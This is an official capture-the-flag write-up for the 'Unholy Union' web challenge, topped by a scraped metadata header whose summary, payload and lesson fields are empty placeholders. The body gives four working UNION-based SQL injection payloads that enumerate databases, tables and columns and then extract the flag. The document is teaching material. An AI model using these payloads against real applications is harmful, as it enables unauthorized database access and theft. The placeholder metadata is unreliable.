---
title: "[Synopsis](#synopsis)"
contest: "hacktheboo-2024"
year: "2024"
difficulty: "medium"
vuln_type: "web_sqli"
attack_chain: "Gun' UNION SELECT NULL, NULL, NULL, NULL, (SELECT GROUP_CONCAT(SCHEMA_NAME) FROM information_schema.schemata) -- - → Gun' UNION SELECT NULL, NULL, NULL, NULL, (SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.tables WHERE TABLE_SCHEMA='halloween_inventory') -- -"
key_payload: "|"
one_liner: "[Synopsis](#synopsis)"
lesson: "|"
quality: "medium"
full_path: "hacktheboo-2024-[Synopsis](#synopsis).full.md"
meta_path: "hacktheboo-2024-[Synopsis](#synopsis).meta.md"
images_removed: true
images_removed_count: 8
schema_version: "v3.1.0-GitHub-Import"
summary: "[Synopsis](#synopsis)"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 4
images_count: 8
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hackthebox/hacktheboo-2024/blob/main/web/[Very Easy] Unholy Union/README.md"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（hacktheboo-2024）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: hacktheboo-2024"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# [Synopsis](#synopsis)

![img](assets/banner.png)


<img src="assets/htb.png" style="margin-left: 20px; zoom: 80%;" align=left />    <font size="6">Unholy Union</font>
  20<sup>th</sup> Oct 2024 / Document No. D24.xxx.xxx

  Prepared By: Xclow3n

  Challenge Author: Xclow3n

  Difficulty: <font color=green>Very Easy</font>

  Classification: Official



# [Synopsis](#synopsis)

Unholy Union is a very easy web challenge designed to help players understand and exploit SQL Injection.

# Skills Required
- Basic knowledge of SQL

# Skills Learned
- SQL Injection

# [Solution](#Solution)

Visiting the web app displays the following page:
![img](assets/home.png)

We can perform a search, which updates the SQL query, and clicking the search button shows the results in both the web app and the debug window.
![img](assets/search.png)

Let's add a quote to see if we can break out of the SQL query and inject our own commands.
![img](assets/error.png)

We get a syntax error, which means we can inject SQL. Let's retrieve all the existing databases using the following query:
```
Gun' UNION SELECT NULL, NULL, NULL, NULL, (SELECT GROUP_CONCAT(SCHEMA_NAME) FROM information_schema.schemata) -- -
```
![img](assets/schema.png)

Running this query shows a database named `halloween_inventory` in addition to the default ones.

Next, let's fetch all the tables in this database with the following query:

```
Gun' UNION SELECT NULL, NULL, NULL, NULL, (SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.tables WHERE TABLE_SCHEMA='halloween_inventory') -- -
```
![img](assets/table.png)

We see a table named `flag`. Now, let's find the columns in this table to retrieve data. Use this query:

```
Gun' UNION SELECT NULL, NULL, NULL, NULL, (SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.columns WHERE table_name='flag') -- -
```
![img](assets/column.png)

Now that we know the column and table names, let's fetch the flag using this query:

```
Gun' UNION SELECT NULL, NULL, NULL, NULL, (SELECT GROUP_CONCAT(flag) FROM flag) -- -
```

![img](assets/flag.png)

This completes the challenge! :)
